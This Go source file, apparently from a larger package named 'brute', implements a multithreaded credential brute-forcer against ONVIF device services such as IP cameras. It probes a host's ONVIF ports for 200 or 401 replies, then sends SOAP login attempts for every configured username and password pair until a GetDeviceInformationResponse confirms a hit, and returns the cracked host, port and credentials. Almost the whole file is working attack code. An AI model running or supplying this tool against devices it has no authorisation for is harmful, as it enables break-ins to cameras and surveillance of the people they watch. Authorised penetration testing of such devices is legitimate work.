package brute

import (
	"context"
	"fmt"
	"io"
	"net/http"
	"strings"
	"sync"
	"sync/atomic"
	"time"
)

func onvifProbe(ctx context.Context, host string, port int, body string, timeout time.Duration) (int, string) {
	url := fmt.Sprintf("http://%s:%d/onvif/device_service", host, port)
	req, err := http.NewRequestWithContext(ctx, "POST", url, strings.NewReader(body))
	if err != nil {
		return 0, ""
	}
	req.Header.Set("Content-Type", "application/soap+xml; charset=utf-8")
	client := &http.Client{Timeout: timeout}
	resp, err := client.Do(req)
	if err != nil {
		return 0, ""
	}
	defer resp.Body.Close()
	data, _ := io.ReadAll(io.LimitReader(resp.Body, 1<<20))
	return resp.StatusCode, string(data)
}

func onvifDiscoverPorts(ctx context.Context, cfg Config) []int {
	unauthBody := fmt.Sprintf(onvifEnvelopeTmpl, "")
	var responsive []int
	for _, port := range cfg.ONVIFPorts {
		status, _ := onvifProbe(ctx, cfg.Host, port, unauthBody, cfg.Timeout)
		if status == 200 || status == 401 {
			responsive = append(responsive, port)
		}
	}
	return responsive
}

func onvifBrute(ctx context.Context, cfg Config) *Result {
	responsive := onvifDiscoverPorts(ctx, cfg)
	if len(responsive) == 0 {
		return nil
	}

	threads := cfg.Threads
	if threads < 1 {
		threads = 1
	}

	type job struct {
		port int
		user string
		pass string
	}

	jobs := make(chan job, threads*2)
	var wg sync.WaitGroup
	var mu sync.Mutex
	var found *Result
	var stop atomic.Bool

	total := len(responsive) * len(cfg.Usernames) * len(cfg.Passwords)
	var completed atomic.Int64

	for i := 0; i < threads; i++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			for j := range jobs {
				if stop.Load() || ctx.Err() != nil {
					completed.Add(1)
					continue
				}

				authBody := fmt.Sprintf(onvifEnvelopeTmpl, onvifBuildAuth(j.user, j.pass))
				status, respBody := onvifProbe(ctx, cfg.Host, j.port, authBody, cfg.Timeout)
				if status == 200 && strings.Contains(respBody, "GetDeviceInformationResponse") {
					mu.Lock()
					if found == nil {
						found = &Result{
							Protocol: "onvif",
							Host:     cfg.Host,
							Port:     j.port,
							Username: j.user,
							Password: j.pass,
						}
					}
					mu.Unlock()
					stop.Store(true)
				}

				c := completed.Add(1)
				if cfg.OnProgress != nil {
					cfg.OnProgress("onvif", int(c), total,
						fmt.Sprintf("%s:%d %s:%s", cfg.Host, j.port, j.user, j.pass))
				}
				if cfg.Delay > 0 {
					time.Sleep(cfg.Delay)
				}
			}
		}()
	}

	for _, port := range responsive {
		for _, user := range cfg.Usernames {
			for _, pass := range cfg.Passwords {
				jobs <- job{port, user, pass}
			}
		}
	}
	close(jobs)
	wg.Wait()

	return found
}
